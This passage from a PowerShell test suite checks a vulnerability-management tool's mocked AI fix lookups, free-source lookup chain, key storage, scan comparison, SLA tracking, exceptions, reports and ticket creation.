Check 'KB fix has an uninstall rollback' ($fx['187901'].Rollback -match 'wusa' -and $fx['187901'].Rollback -match '/uninstall')


# 9b. AI mode (Claude API) with the API simulated: request shape, pause_turn, refusal, key storage.
$script:ApiCalls = New-Object System.Collections.Generic.List[object]
$script:ApiReplies = New-Object System.Collections.Queue
function Invoke-ClaudeApi($Body, [string]$ApiKey) { $script:ApiCalls.Add(($Body | ConvertTo-Json -Depth 30 -Compress)); $script:ApiReplies.Dequeue() }
$fence = '```'
$good = "Here is the fix.`n`n${fence}detect`n`$v = 1`nif (`$v) { 'AFFECTED'; exit 1 }`n${fence}`n`n${fence}fix`nSet-ItemProperty -Path 'HKLM:\SOFTWARE\Vendor' -Name Safe -Value 1`nexit 3010`n${fence}`n`nSource: https://vendor.example.com/advisory-123. A restart is needed."
$script:ApiReplies.Enqueue(([pscustomobject]@{ model = 'claude-opus-5-5'; stop_reason = 'pause_turn'; usage = [pscustomobject]@{ input_tokens = 100; output_tokens = 10 }; content = @([pscustomobject]@{ type = 'text'; text = 'Searching the vendor site. ' }) }))
$script:ApiReplies.Enqueue(([pscustomobject]@{ model = 'claude-opus-5-5'; stop_reason = 'end_turn'; usage = [pscustomobject]@{ input_tokens = 200; output_tokens = 300 }; content = @([pscustomobject]@{ type = 'text'; text = $good }) }))
$ai = Invoke-ClaudeVulnFix $by['57608'] 'test-key' 'claude-opus-5-5' $true
Check 'AI: scripts read from the answer' ($ai.Detect -match "exit 1" -and $ai.Fix -match 'Set-ItemProperty' -and $ai.Type -eq 'Script' -and $ai.Reboot -and $ai.Source -eq 'Claude (API)' -and $ai.Confidence -eq 'Needs review')
Check 'AI: source URL and token use listed' (@($ai.Sources | Where-Object { $_.Detail -eq 'https://vendor.example.com/advisory-123.' -or $_.Detail -eq 'https://vendor.example.com/advisory-123' }).Count -eq 1 -and $ai.Sources[0].Detail -match '300 input \+ 310 output') (($ai.Sources | ForEach-Object Detail) -join ' | ')
Check 'AI: pause_turn continued (2 calls, answer sent back)' ($script:ApiCalls.Count -eq 2 -and ($script:ApiCalls[1] | ConvertFrom-Json).messages.Count -eq 2)
$b0 = $script:ApiCalls[0] | ConvertFrom-Json
Check 'AI: request has model, web search/fetch, fallbacks, effort' ($b0.model -eq 'claude-opus-5-5' -and @($b0.tools).type -contains 'web_search_20260209' -and @($b0.tools).type -contains 'web_fetch_20260209' -and $b0.fallbacks -eq 'default' -and $b0.output_config.effort -eq 'high' -and -not $b0.thinking -and -not $b0.temperature)
Check 'AI: no IP address or host name is sent' ($script:ApiCalls[0] -notmatch '10\.1\.1\.' -and $script:ApiCalls[0] -notmatch 'contoso\.local')
$script:ApiCalls.Clear()
$script:ApiReplies.Enqueue(([pscustomobject]@{ model = 'claude-haiku-5-5'; stop_reason = 'end_turn'; content = @([pscustomobject]@{ type = 'text'; text = $good }) }))
$null = Invoke-ClaudeVulnFix $by['57608'] 'test-key' 'claude-haiku-5-5' $false
$b1 = $script:ApiCalls[0] | ConvertFrom-Json
Check 'AI: without web search no tools; Haiku without fallbacks' (-not $b1.tools -and -not $b1.fallbacks)
$script:ApiReplies.Enqueue(([pscustomobject]@{ model = 'claude-opus-5-5'; stop_reason = 'refusal'; stop_details = [pscustomobject]@{ category = 'cyber' }; content = @() }))
$e = $null; try { $null = Invoke-ClaudeVulnFix $by['57608'] 'k' } catch { $e = $_.Exception.Message }
Check 'AI: a refusal is reported' ($e -match 'declined' -and $e -match 'cyber') $e
$script:ApiReplies.Enqueue(([pscustomobject]@{ model = 'claude-opus-5-5'; stop_reason = 'end_turn'; content = @([pscustomobject]@{ type = 'text'; text = 'No scripts here.' }) }))
$e = $null; try { $null = Invoke-ClaudeVulnFix $by['57608'] 'k' } catch { $e = $_.Exception.Message }
Check 'AI: an answer without scripts is reported' ($e -match 'no detect and fix') $e
$e = $null; try { $null = Invoke-ClaudeVulnFix $by['57608'] '' } catch { $e = $_.Exception.Message }
Check 'AI: no key = clear message' ($e -match 'No Claude API key') $e
$script:ClaudeKeyPath = Join-Path $tmp 'claude-api.key'; $script:ClaudeSettingsPath = Join-Path $tmp 'claude-api.json'
$envKey = $env:ANTHROPIC_API_KEY; $env:ANTHROPIC_API_KEY = $null
Save-ClaudeApiKey 'sk-ant-test-1234567890'
Check 'AI: key stored encrypted and read back' ((Get-ClaudeApiKey) -eq 'sk-ant-test-1234567890' -and (Get-Content -LiteralPath $script:ClaudeKeyPath -Raw) -notmatch 'sk-ant')
Remove-ClaudeApiKey
Check 'AI: key removed' (-not (Get-ClaudeApiKey))
$env:ANTHROPIC_API_KEY = $envKey
Save-ClaudeSettings ([pscustomobject]@{ Model = 'claude-sonnet-5-5'; WebSearch = $false })
$cs = Get-ClaudeSettings
Check 'AI: model and web search setting saved' ($cs.Model -eq 'claude-sonnet-5-5' -and -not $cs.WebSearch)
$aiFix = $ai

# 9c. ChatGPT, Gemini and Ollama with the HTTP call simulated; keys and settings per provider.
$script:HttpCalls = New-Object System.Collections.Generic.List[object]
$script:HttpReplies = New-Object System.Collections.Queue
function Invoke-AiHttp([string]$Provider, [string]$Uri, [hashtable]$Headers, $Body, [string]$Method = 'Post', [int]$TimeoutSec = 600) {
    $script:HttpCalls.Add([pscustomobject]@{ Provider = $Provider; Uri = $Uri; Headers = $Headers; Body = $(if ($null -ne $Body) { $Body | ConvertTo-Json -Depth 30 -Compress } else { '' }) })
    $script:HttpReplies.Dequeue()
}
$aiS = Get-AiSettings
Check 'AI providers: default is Claude, six listed (with OpenRouter and Groq)' ($aiS.Provider -eq 'Claude' -and @($script:AiProviders.Keys).Count -eq 6)
$aiS.Provider = 'OpenAI'; $aiS.WebSearch = $true   # (9b saved web search off)
$script:HttpReplies.Enqueue([pscustomobject]@{ model = 'gpt-6.2-astra'; status = 'completed'; usage = [pscustomobject]@{ input_tokens = 50; output_tokens = 60 }
    output = @([pscustomobject]@{ type = 'web_search_call' }, [pscustomobject]@{ type = 'message'; content = @([pscustomobject]@{ type = 'output_text'; text = $good; annotations = @([pscustomobject]@{ type = 'url_citation'; url = 'https://openai.example/kb' }) }) }) })
$o = Invoke-AiVulnFix $by['57608'] $aiS 'sk-openai'
$c = $script:HttpCalls[-1]; $cb = $c.Body | ConvertFrom-Json
Check 'ChatGPT: scripts read, source and citation listed' ($o.Fix -match 'Set-ItemProperty' -and $o.Source -eq 'ChatGPT (API)' -and $o.Confidence -eq 'Needs review' -and @($o.Sources | Where-Object Detail -eq 'https://openai.example/kb').Count -eq 1 -and $o.Sources[0].Detail -match '50 input') (($o.Sources | ForEach-Object Detail) -join ' | ')
Check 'ChatGPT: Responses API with bearer key, model and web search' ($c.Uri -eq 'https://api.openai.com/v1/responses' -and $c.Headers.Authorization -eq 'Bearer sk-openai' -and $cb.model -eq $aiS.Models.OpenAI -and @($cb.tools).type -contains 'web_search') "uri=$($c.Uri) auth=$($c.Headers.Authorization) model=$($cb.model)/$($aiS.Models.OpenAI) tools=$(@($cb.tools).type -join ',')"
Check 'ChatGPT: no IP address or host name is sent' ($c.Body -notmatch '10\.1\.1\.' -and $c.Body -notmatch 'contoso\.local')
$script:HttpReplies.Enqueue([pscustomobject]@{ status = 'completed'; output = @([pscustomobject]@{ type = 'message'; content = @([pscustomobject]@{ type = 'refusal'; refusal = 'cannot help' }) }) })
$e = $null; try { $null = Invoke-AiVulnFix $by['57608'] $aiS 'k' } catch { $e = $_.Exception.Message }
Check 'ChatGPT: a refusal is reported' ($e -match 'declined') $e
$e = $null; try { $null = Invoke-AiVulnFix $by['57608'] $aiS '' } catch { $e = $_.Exception.Message }
Check 'ChatGPT: no key = clear message' ($e -match 'No ChatGPT') $e
$aiS.Provider = 'Gemini'
$script:HttpReplies.Enqueue([pscustomobject]@{ candidates = @([pscustomobject]@{ finishReason = 'STOP'; content = [pscustomobject]@{ parts = @([pscustomobject]@{ text = $good }) }
    groundingMetadata = [pscustomobject]@{ groundingChunks = @([pscustomobject]@{ web = [pscustomobject]@{ uri = 'https://gemini.example/src' } }) } }); usageMetadata = [pscustomobject]@{ promptTokenCount = 10; candidatesTokenCount = 20 } })
$g = Invoke-AiVulnFix $by['57608'] $aiS 'gm-key'
$c = $script:HttpCalls[-1]; $cb = $c.Body | ConvertFrom-Json
Check 'Gemini: scripts read, grounding source listed' ($g.Detect -match 'exit 1' -and $g.Source -eq 'Gemini (API)' -and @($g.Sources | Where-Object Detail -eq 'https://gemini.example/src').Count -eq 1)
Check 'Gemini: generateContent with key header and Google Search' ($c.Uri -like "*/v1beta/models/$($aiS.Models.Gemini):generateContent" -and $c.Headers['x-goog-api-key'] -eq 'gm-key' -and $c.Body -match 'google_search' -and $cb.contents[0].parts[0].text -match 'SMB Signing') "uri=$($c.Uri) key=$($c.Headers['x-goog-api-key']) search=$($c.Body -match 'google_search') text=$([string]$cb.contents[0].parts[0].text).Substring(0, 40)"
$script:HttpReplies.Enqueue([pscustomobject]@{ candidates = @([pscustomobject]@{ finishReason = 'SAFETY'; content = $null }) })
$e = $null; try { $null = Invoke-AiVulnFix $by['57608'] $aiS 'k' } catch { $e = $_.Exception.Message }
Check 'Gemini: a blocked answer is reported' ($e -match 'declined' -and $e -match 'SAFETY') $e
$aiS.Provider = 'Ollama'
$script:HttpReplies.Enqueue([pscustomobject]@{ model = 'llama3.1'; message = [pscustomobject]@{ role = 'assistant'; content = $good } })
$l = Invoke-AiVulnFix $by['57608'] $aiS ''
$c = $script:HttpCalls[-1]
Check 'Ollama: works without a key, on this PC' ($l.Fix -match 'Set-ItemProperty' -and $l.Source -eq 'Local AI (Ollama) (API)' -and $c.Uri -eq 'http://localhost:11434/api/chat' -and $c.Headers.Count -eq 0 -and $l.Sources[0].Detail -match 'no web search')
$script:HttpReplies.Enqueue([pscustomobject]@{ data = @([pscustomobject]@{ id = 'gpt-6.2-astra' }, [pscustomobject]@{ id = 'whisper-1' }, [pscustomobject]@{ id = 'gpt-6.2-sol' }, [pscustomobject]@{ id = 'gpt-realtime' }) })
$ml = @(Get-AiModelList 'OpenAI' 'k' $aiS)
Check 'model list: ChatGPT text models only' ($ml -contains 'gpt-6.2-astra' -and $ml -contains 'gpt-6.2-sol' -and $ml -notcontains 'whisper-1' -and $ml -notcontains 'gpt-realtime') ($ml -join ',')
$script:HttpReplies.Enqueue([pscustomobject]@{ models = @([pscustomobject]@{ name = 'models/gemini-4-hydrogen'; supportedGenerationMethods = @('generateContent', 'countTokens') }, [pscustomobject]@{ name = 'models/text-embedding-005'; supportedGenerationMethods = @('embedContent') }) })
$ml = @(Get-AiModelList 'Gemini' 'k' $aiS)
Check 'model list: Gemini generateContent models only' ($ml.Count -eq 1 -and $ml[0] -eq 'gemini-4-hydrogen') ($ml -join ',')
$envO = $env:OPENAI_API_KEY; $env:OPENAI_API_KEY = $null
Save-AiApiKey 'OpenAI' 'sk-openai-test-123'
Check 'keys: ChatGPT key stored encrypted in its own file' ((Get-AiApiKey 'OpenAI') -eq 'sk-openai-test-123' -and (Test-Path (Join-Path $tmp 'openai-api.key')) -and (Get-Content (Join-Path $tmp 'openai-api.key') -Raw) -notmatch 'sk-openai')
Check 'keys: the Claude key is separate' ((Get-AiApiKey 'Claude') -ne 'sk-openai-test-123')
Remove-AiApiKey 'OpenAI'
Check 'keys: ChatGPT key removed' (-not (Get-AiApiKey 'OpenAI'))
$env:OPENAI_API_KEY = $envO
$aiS.Provider = 'Gemini'; $aiS.Models.Gemini = 'gemini-test-model'; $aiS.Models.Claude = 'claude-sonnet-5-5'; $aiS.WebSearch = $false
Save-AiSettings $aiS
$back = Get-AiSettings
Check 'settings: provider, model per provider and web search saved' ($back.Provider -eq 'Gemini' -and $back.Models.Gemini -eq 'gemini-test-model' -and -not $back.WebSearch -and (Get-ClaudeSettings).Model -eq 'claude-sonnet-5-5')
Remove-Item -LiteralPath $script:AiSettingsPath, $script:ClaudeSettingsPath -ErrorAction SilentlyContinue
Check 'settings: back to the defaults' ((Get-AiSettings).Provider -eq 'Claude')

# 9d. Find fix = the search chain: free open sources first, then free AI, then the API (all simulated, no internet).
$script:FreeCalls = New-Object System.Collections.Generic.List[string]
$script:FreeData = [ordered]@{}
function Invoke-FreeGet([string]$Uri, [double]$Hours = 24, [switch]$Raw) {
    $script:FreeCalls.Add($Uri)
    foreach ($k in $script:FreeData.Keys) { if ($Uri -match $k) { return $script:FreeData[$k] } }
    throw "not found at $(([Uri]$Uri).Host)"
}
function Invoke-AiHttp([string]$Provider, [string]$Uri, [hashtable]$Headers, $Body, [string]$Method = 'Post', [int]$TimeoutSec = 600) {
    $script:HttpCalls.Add([pscustomobject]@{ Provider = $Provider; Uri = $Uri; Headers = $Headers; Body = $(if ($null -ne $Body) { $Body | ConvertTo-Json -Depth 30 -Compress } else { '' }) })
    if ($Uri -like '*/api/tags') { throw 'Ollama is not running' }
    $r = $script:HttpReplies.Dequeue(); if ($r -is [string]) { throw $r }; $r
}
function Find-MsrcFix($Vuln) {
    if ("$($Vuln.CveText)" -match 'CVE-2099-1111') { return [pscustomobject]@{ PluginId = $Vuln.PluginId; Type = 'Windows update'; Action = 'Install KB5099999'; Detect = 'exit 1'; Fix = ''; Kbs = @('5099999'); App = ''; AppPattern = ''; FixedVersion = ''; Reboot = $true; Note = ''; Confidence = 'High'; Source = 'Microsoft (MSRC)'; Sources = @([pscustomobject]@{ Ok = $true; Source = 'Microsoft (MSRC)'; Detail = '1 of 1 CVE(s) found' }) } }
    throw 'Microsoft does not know it: this is not a Microsoft product.'
}
$script:NvdNoWait = $true
$script:FreeData['known_exploited_vulnerabilities\.csv'] = "cveID,vendorProject,product,vulnerabilityName,dateAdded,shortDescription,requiredAction,dueDate,knownRansomwareCampaignUse,notes`r`nCVE-2024-20666,Microsoft,Windows,BitLocker bypass,2024-01-09,x,Apply mitigations per vendor instructions.,2024-01-30,Known,n`r`nCVE-2099-0001,Apache,Tomcat,Tomcat issue,2099-01-01,x,Upgrade Tomcat.,2099-02-01,Unknown,n"
$script:FreeData['api\.first\.org'] = [pscustomobject]@{ data = @([pscustomobject]@{ cve = 'CVE-2024-20666'; epss = '0.42' }, [pscustomobject]@{ cve = 'CVE-2024-20674'; epss = '0.05' }) }
$script:FreeData['nvd\.nist\.gov.*CVE-2099-0001'] = [pscustomobject]@{ vulnerabilities = @([pscustomobject]@{ cve = [pscustomobject]@{ id = 'CVE-2099-0001'
    references = @([pscustomobject]@{ url = 'https://tomcat.apache.org/security-10.html'; tags = @('Vendor Advisory') }, [pscustomobject]@{ url = 'https://blog.example/news'; tags = @('Third Party Advisory') })
    configurations = @([pscustomobject]@{ nodes = @([pscustomobject]@{ cpeMatch = @(
        [pscustomobject]@{ vulnerable = $true; criteria = 'cpe:2.3:a:apache:tomcat:*:*:*:*:*:*:*:*'; versionEndExcluding = '9.0.98' },
        [pscustomobject]@{ vulnerable = $true; criteria = 'cpe:2.3:a:apache:tomcat:*:*:*:*:*:*:*:*'; versionEndExcluding = '10.1.30' }) }) }) } }) }
$script:FreeData['html\.duckduckgo\.com'] = '<div><a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fvendor.example.com%2Fadvisory%2Dappliance&amp;rut=abc">Vendor <b>advisory</b></a></div><a class="result__a" href="https://duckduckgo.com/y.js?ad=1">Ad</a>'
$mk = { param($id, $name, $cve) [pscustomobject]@{ PluginId = $id; Name = $name; Severity = 'High'; Cvss = '8.1'; Findings = '2'; CveText = $cve; Cves = @(); Synopsis = 's'; Description = 'd'; Solution = ''; SeeAlso = '' } }
$vMs = & $mk '900001' 'Some Windows component weakness' 'CVE-2099-1111'
$vNvd = & $mk '900002' 'Web container multiple vulnerabilities' 'CVE-2099-0001'
$vNone = & $mk '900003' 'Vendor appliance weak configuration' ''
$ch = Get-AiSettings
Check 'chain settings: defaults (free sources, DuckDuckGo, 4 free AI, Claude API, 7 days)' ($ch.FreeSources -and $ch.WebEngine -eq 'DuckDuckGo' -and (@($ch.FreeAi) -join ',') -eq 'Ollama,Gemini,OpenRouter,Groq' -and $ch.PaidApi -eq 'Claude' -and $ch.CacheDays -eq 7)
$keys = @{ Claude = 'sk-claude'; OpenAI = ''; Gemini = ''; Ollama = ''; OpenRouter = 'or-key'; Groq = '' }
$c0 = $script:HttpCalls.Count; $steps = New-Object System.Collections.Generic.List[string]
$f = Find-VulnFixChain $vMs $ch @() @() $keys { param($t) $steps.Add($t) }
Check 'chain: Microsoft KB found -> stops, no AI asked' ($f.Type -eq 'Windows update' -and $f.Source -eq 'Microsoft (MSRC)' -and $script:HttpCalls.Count -eq $c0) "$($f.Type) $($f.Source) ai calls $($script:HttpCalls.Count - $c0)"
Check 'chain: search trail starts offline, then step 1' ($f.Sources[0].Source -like '0. *' -and @($f.Sources | Where-Object { $_.Source -eq '1. Microsoft (MSRC)' -and $_.Ok }).Count -eq 1 -and $steps.Count -ge 2) (($f.Sources | ForEach-Object Source) -join ' | ')
$f = Find-VulnFixChain $vNvd $ch @() @() $keys
Check 'chain: NVD fixed version -> app upgrade to the newest fixed version, no AI' ($f.Type -eq 'App upgrade' -and $f.FixedVersion -eq '10.1.30' -and $f.Source -eq 'NVD (fixed version)' -and $script:HttpCalls.Count -eq $c0) "$($f.Type) $($f.FixedVersion) $($f.Source)"
Check 'chain: CISA KEV noted on the fix' ($f.Note -match 'CISA KEV' -and @($f.Sources | Where-Object { $_.Source -eq '1. CISA KEV' -and $_.Ok }).Count -eq 1) $f.Note
Check 'chain: only CVE numbers / names sent to free sources' (@($script:FreeCalls | Where-Object { $_ -match '10\.1\.1\.|contoso' }).Count -eq 0)
$script:HttpReplies.Clear()
$script:HttpReplies.Enqueue([pscustomobject]@{ model = 'some/free-model:free'; choices = @([pscustomobject]@{ finish_reason = 'stop'; message = [pscustomobject]@{ role = 'assistant'; content = $good } }); usage = [pscustomobject]@{ prompt_tokens = 70; completion_tokens = 80 } })
$c0 = $script:HttpCalls.Count
$f = Find-VulnFixChain $vNone $ch @() @() $keys
$calls = @($script:HttpCalls | Select-Object -Skip $c0)
Check 'chain: no free source fix -> free AI in order: Ollama (not running), Gemini (no key), OpenRouter answers' ($f.Source -eq 'OpenRouter (free AI)' -and $f.Fix -match 'Set-ItemProperty' -and @($f.Sources | Where-Object { $_.Source -eq '2. Local AI (Ollama)' -and -not $_.Ok }).Count -eq 1 -and @($f.Sources | Where-Object { $_.Source -eq '2. Gemini' -and $_.Detail -match 'no key' }).Count -eq 1) (($f.Sources | ForEach-Object { "$($_.Source)=$($_.Detail)" }) -join ' | ')
$orCall = @($calls | Where-Object { $_.Uri -eq 'https://openrouter.ai/api/v1/chat/completions' })[0]
Check 'chain: OpenRouter called with bearer key, free model and the links found (DuckDuckGo)' ($orCall -and $orCall.Headers.Authorization -eq 'Bearer or-key' -and ($orCall.Body | ConvertFrom-Json).model -eq 'openrouter/free' -and $orCall.Body -match 'vendor.example.com/advisory-appliance') "$($orCall.Uri)"
Check 'chain: DuckDuckGo link decoded, ad skipped' (@(Search-FreeWeb 'x' $ch).Count -eq 1 -and (Search-FreeWeb 'x' $ch)[0].Url -eq 'https://vendor.example.com/advisory-appliance')
$script:HttpReplies.Clear(); $script:HttpReplies.Enqueue('OpenRouter rate limit reached')
$script:ApiReplies.Enqueue(([pscustomobject]@{ model = 'claude-opus-5-5'; stop_reason = 'end_turn'; usage = [pscustomobject]@{ input_tokens = 5; output_tokens = 6 }; content = @([pscustomobject]@{ type = 'text'; text = $good }) }))
$f = Find-VulnFixChain $vNone $ch @() @() $keys
Check 'chain: free AI failed -> the API (Claude) answers, the failure is in the trail' ($f.Source -eq 'Claude (API)' -and @($f.Sources | Where-Object { $_.Source -eq '2. OpenRouter' -and $_.Detail -match 'rate limit' }).Count -eq 1 -and @($f.Sources | Where-Object { $_.Source -eq '3. Claude (API)' -and $_.Ok }).Count -eq 1) (($f.Sources | ForEach-Object { "$($_.Source)=$($_.Detail)" }) -join ' | ')
$off = $ch.PSObject.Copy(); $off.FreeAi = @(); $off.PaidApi = ''; $off.FreeSources = $false
$f = Find-VulnFixChain $vNone $off @() @() $keys
Check 'chain: everything off -> no fix, clear message' ($f.Type -eq 'Manual' -and $f.Action -match 'No source found' -and @($f.Sources | Where-Object { $_.Detail -match 'turned off' }).Count -ge 3)
$f = Find-VulnFixChain $by['57608'] $ch @() @() $keys
Check 'chain: a built-in fix needs no search' ($f.Type -eq 'Config hardening' -and $f.Source -eq 'Built-in')
$rk = Get-VulnRisk @($by['187901'], $by['57608'])
Check 'risk: KEV (ransomware) and the highest EPSS of the CVEs' ($rk.Risk['187901'].Kev -and $rk.Risk['187901'].Ransomware -and $rk.Risk['187901'].Epss -eq 0.42 -and $rk.Risk['187901'].KevDue -eq '2024-01-30' -and -not $rk.Risk['57608'].Kev -and -not $rk.Errors) ($rk.Risk['187901'] | Out-String)
$script:KevIndex = $null; $script:FreeData.Remove('known_exploited_vulnerabilities\.csv')
$rk = Get-VulnRisk @($by['187901'])
Check 'risk: an unreachable source is reported, EPSS still read' ($rk.Errors -match 'CISA KEV' -and $rk.Risk['187901'].Epss -eq 0.42)
Save-VulnFixCache @{ '900003' = $f; '900009' = $vNone }
$cache = Get-VulnFixCache 7
Check 'cache: saved answers read back' ($cache.ContainsKey('900003') -and $cache['900003'].Fix.Type -eq 'Config hardening' -and $cache['900003'].Saved)
Check 'cache: 0 days = not used' ((Get-VulnFixCache 0).Count -eq 0)
Clear-VulnLookupCache
Check 'cache: cleared' ((Get-VulnFixCache 7).Count -eq 0)
$k1 = Get-VulnFixKey ([pscustomobject]@{ Type = 'Windows update'; Kbs = @('2', '1') }) 'a'; $k2 = Get-VulnFixKey ([pscustomobject]@{ Type = 'Windows update'; Kbs = @('1', '2') }) 'b'
$k3 = Get-VulnFixKey ([pscustomobject]@{ Type = 'Script'; Source = 'Claude (API)'; Sources = @() }) 'c'
Check 'group key: same KBs = same fix, AI scripts stay separate' ($k1 -eq $k2 -and $k3 -eq 'ONE:c')
$ch.FreeAi = @('Groq', 'Ollama'); $ch.PaidApi = ''; $ch.WebEngine = 'SearXNG'; $ch.SearxUrl = 'http://searx.local'; $ch.CacheDays = 3
Save-AiSettings $ch
$b2 = Get-AiSettings
Check 'chain settings: saved and read back' ((@($b2.FreeAi) -join ',') -eq 'Groq,Ollama' -and $b2.PaidApi -eq '' -and $b2.WebEngine -eq 'SearXNG' -and $b2.SearxUrl -eq 'http://searx.local' -and $b2.CacheDays -eq 3)
Remove-Item -LiteralPath $script:AiSettingsPath, $script:ClaudeSettingsPath -ErrorAction SilentlyContinue

# 9e. Vulnerability management: scan history, rescan comparison, SLA, exceptions, owners, report, tickets, Tenable API.
$script:VulnScansDir = Join-Path $tmp 'scans'; $script:VulnExceptionsPath = Join-Path $tmp 'vuln-exceptions.json'
$script:VulnSettingsPath = Join-Path $tmp 'vuln-settings.json'; $script:VulnTicketsPath = Join-Path $tmp 'vuln-tickets.json'
$script:ClaudeKeyPath = Join-Path $tmp 'claude-api.key'
$src = @(Import-Csv -LiteralPath (Join-Path $data 'tenable-sample.csv'))
$s1 = Join-Path $tmp 'scan1.csv'; $s2 = Join-Path $tmp 'scan2.csv'; $s3 = Join-Path $tmp 'scan3.csv'
$src | Export-Csv -LiteralPath $s1 -NoTypeInformation -Encoding UTF8
$new = $src | Where-Object { $_.'Plugin ID' -eq '63155' } | Select-Object -First 1 | ForEach-Object { $x = $_.PSObject.Copy(); $x.Host = '10.1.1.22'; $x }
@($src | Where-Object { -not (($_.'Plugin ID' -eq '57608' -and $_.Host -eq '10.1.1.20') -or $_.'Plugin ID' -eq '166555') }) + @($new) | Export-Csv -LiteralPath $s2 -NoTypeInformation -Encoding UTF8
@(Import-Csv -LiteralPath $s2) + @($src | Where-Object { $_.'Plugin ID' -eq '166555' }) | Export-Csv -LiteralPath $s3 -NoTypeInformation -Encoding UTF8
$a1 = Add-VulnScan $s1 'first' (Get-Date).AddDays(-40)
$a1b = Add-VulnScan $s1 'again' (Get-Date)
$a2 = Add-VulnScan $s2 '' (Get-Date).AddDays(-10)
$a3 = Add-VulnScan $s3 '' (Get-Date)
Check 'scans: recorded per server, the same file only once' ($a1.HostLevel -and $a1.Vulns -ge 9 -and $a1b.Id -eq $a1.Id -and @(Get-VulnScanIndex).Count -eq 3) ($a1 | Out-String)
$c = Compare-VulnScans $a1.Id $a2.Id
$cs = @{}; foreach ($r in $c.Rows) { $cs["$($r.PluginId)|$($r.Host)"] = $r.Status }
Check 'compare: fixed, still open and new per server' ($c.PerHost -and $cs['57608|10.1.1.20'] -eq 'Fixed' -and $cs['166555|10.1.1.21'] -eq 'Fixed' -and $cs['63155|10.1.1.22'] -eq 'New' -and $cs['104743|10.1.1.23'] -eq 'Still open' -and $c.Counts.Fixed -eq 2 -and $c.Counts.New -eq 1) ($c.Counts | Out-String)
$c2 = Compare-VulnScans $a2.Id $a3.Id
Check 'compare: back after a fix = Reopened' (@($c2.Rows | Where-Object { $_.PluginId -eq '166555' -and $_.Status -eq 'Reopened' }).Count -eq 1 -and $c2.Counts.Reopened -eq 1)
$mt = Get-VulnMttr
Check 'MTTR from the fixed findings (30 days)' ($mt -ge 29 -and $mt -le 31) "got $mt"
$vs = Get-VulnSettings; $vs.Sla.Medium = 30; $vs.Owners = @([pscustomobject]@{ Team = 'SQL team'; Email = 'sql@example.com'; Match = 'SRV-SQL*;10.1.1.21' }); Save-VulnSettings $vs
$vs = Get-VulnSettings
Check 'settings: SLA days and owners saved' ($vs.Sla.Medium -eq 30 -and $vs.Sla.Critical -eq 15 -and @($vs.Owners).Count -eq 1)
$d57 = Get-VulnDue '57608' 'Medium' $vs
$d201 = Get-VulnDue '201234' 'Critical' $vs
Check 'SLA: first seen 40 days ago = overdue for Medium (30) and Critical (15)' ($d57.State -eq 'Overdue' -and $d57.DaysLeft -eq -10 -and $d201.State -eq 'Overdue') "$($d57.Text) / $($d201.Text)"
$e = $null; try { Add-VulnException '57608' 'SMB' 'reason' 'CISO' (Get-Date).AddDays(-1) | Out-Null } catch { $e = $_.Exception.Message }
Check 'exception: expiry in the past refused' ($e -match 'future')
$e = $null; try { Add-VulnException '57608' 'SMB' '' 'CISO' (Get-Date).AddDays(30) | Out-Null } catch { $e = $_.Exception.Message }
Check 'exception: reason required' ($e -match 'reason')
$ex1 = Add-VulnException '57608' 'SMB Signing not required' 'Legacy printers need SMB without signing' 'CISO' (Get-Date).AddDays(60)
Check 'exception: no SLA while it is active' ((Get-VulnDue '57608' 'Medium' $vs).State -eq 'Exception' -and (Get-VulnExceptionState $ex1) -eq 'Active')
Revoke-VulnException $ex1.Id
Check 'exception: revoked = SLA again' ((Get-VulnDue '57608' 'Medium' $vs).State -eq 'Overdue' -and (Get-VulnExceptionState @(Get-VulnExceptions)[0]) -eq 'Revoked')
Check 'owners: by server name and by IP' ((Get-VulnOwner 'srv-sql-01.contoso.local' '' $vs).Team -eq 'SQL team' -and (Get-VulnOwner '' '10.1.1.21' $vs).Team -eq 'SQL team' -and -not (Get-VulnOwner 'SRV-WEB-02' '10.1.1.23' $vs))
$origNotify = ${function:Get-NotifySettings}
function Get-NotifySettings { [pscustomobject]@{ SmtpServer = 'smtp.example.com'; SmtpPort = 25; From = 'tool@example.com'; To = 'secops@example.com'; UseSsl = $false; UseCredential = $false } }
$al = @(Send-VulnSlaAlert $vs -WhatIf)
$own = @($al | Where-Object { $_.To -eq 'sql@example.com' })[0]
Check 'SLA alert: one mail for all, one for the SQL team with only its servers' ($al.Count -eq 2 -and $al[0].To -eq 'secops@example.com' -and $own -and $own.Html -match '10\.1\.1\.21' -and $own.Html -notmatch '10\.1\.1\.23') (($al | ForEach-Object { "$($_.To): $($_.Subject)" }) -join ' | ')
$om = @(Send-VulnOwnerMails @(Import-VulnHostList $s3) $rep.Vulnerabilities $vs -WhatIf)
Check 'owner mails: SQL team mail, the rest reported as without owner' (@($om | Where-Object { $_.To -eq 'sql@example.com' }).Count -eq 1 -and @($om | Where-Object { $_ -is [string] -and $_ -match 'without an owner' }).Count -eq 1) (($om | ForEach-Object { if ($_ -is [string]) { $_ } else { $_.To } }) -join ' | ')
$rp = New-VulnReport (Join-Path $tmp 'report.html') $vs @{ '187901' = [pscustomobject]@{ Kev = $true } }
$html = Get-Content -LiteralPath $rp.File -Raw
Check 'report: KPIs, trend, top risks, exceptions; no IP addresses' ($html -match 'Top open risks' -and $html -match '<svg' -and $html -match 'Overdue \(SLA\)' -and $html -match 'Exceptions' -and $html -match 'Yes \(CISA KEV\)' -and $html -notmatch '10\.1\.1\.') "open $($rp.Open), overdue $($rp.Overdue)"
$td = New-VulnTicketData $by['166555'] $fx['166555'] @(Import-VulnHostList $s3) (Get-VulnDue '166555' 'High' $vs)
Check 'ticket: subject, High priority, servers and fix in the text' ($td.Subject -like 'Vulnerability 166555:*' -and $td.Priority -eq 'High' -and $td.Servers -eq 1 -and $td.Description -match 'EnableCertPaddingCheck') ($td | Out-String)
$vs.Ticket.Url = 'https://sdp.example.local:8080'; $vs.Ticket.Group = 'Windows'; Save-VulnSettings $vs
Save-VulnSecret 'sdp-key' 'TEST-KEY-123'
function Invoke-RestMethod { param($Method, $Uri, $Headers, [switch]$UseBasicParsing, $ContentType, $Body) $script:SdpCall = @{ Uri = $Uri; Headers = $Headers; Body = $Body }; [pscustomobject]@{ response_status = [pscustomobject]@{ status = 'success' }; request = [pscustomobject]@{ id = '4711' } } }
$tk = New-SdpTicket $td (Get-VulnSettings)
Remove-Item function:Invoke-RestMethod
$tb = [Uri]::UnescapeDataString(($script:SdpCall.Body -replace '^input_data=', '')) | ConvertFrom-Json
